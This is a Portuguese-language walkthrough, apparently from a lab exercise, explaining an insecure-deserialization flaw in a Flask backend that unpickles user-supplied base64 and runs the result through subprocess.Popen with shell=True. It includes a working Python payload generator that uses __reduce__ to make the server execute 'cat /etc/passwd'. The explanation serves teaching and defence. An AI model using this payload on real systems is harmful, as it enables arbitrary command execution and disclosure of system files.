O backend da aplicação Flask faz:

Recebe uma string em base64 do usuário.

Decodifica para bytes.

Desserializa (faz um pickle.loads()) desse dado para transformar em um objeto Python.

Passa esse objeto para subprocess.Popen para executar um comando no sistema operacional.

O segredo do payload está no método especial __reduce__ que podemos definir numa classe Python.

Esse método diz para o pickle o que retornar quando desserializado.

Para funcionar com esse backend, o payload deve desserializar para uma string contendo o comando shell a ser executado.

Exemplo do __reduce__:

python
def __reduce__(self):
    return (str, ("cat /etc/passwd",))
Isso faz com que o objeto, ao ser desserializado, seja transformado na string "cat /etc/passwd".

Essa string vai para subprocess.Popen(..., shell=True) e executa o comando no servidor.

Em resumo, o payload “engana” o servidor para executar um comando arbitrário que o atacante escolhe.

Por que o pickle é perigoso?
O pickle é um módulo Python que pode salvar (serializar) e carregar (desserializar) objetos Python complexos.

Porém, não há nenhuma proteção embutida para impedir a execução de código arbitário durante a desserialização.

Isso significa que um atacante pode criar um payload malicioso que executa código, por exemplo, executando comandos do sistema operacional, acessando arquivos, ou até instalando malware.

ex:

import pickle
import base64

class Exploit:
    def __reduce__(self):
        # Retorna uma string, que será interpretada pelo shell
        return (str, ("cat /etc/passwd",))

# Serializa
payload = pickle.dumps(Exploit())

# Codifica em base64.urlsafe, igual ao backend
b64_payload = base64.urlsafe_b64encode(payload).decode()
print(b64_payload)

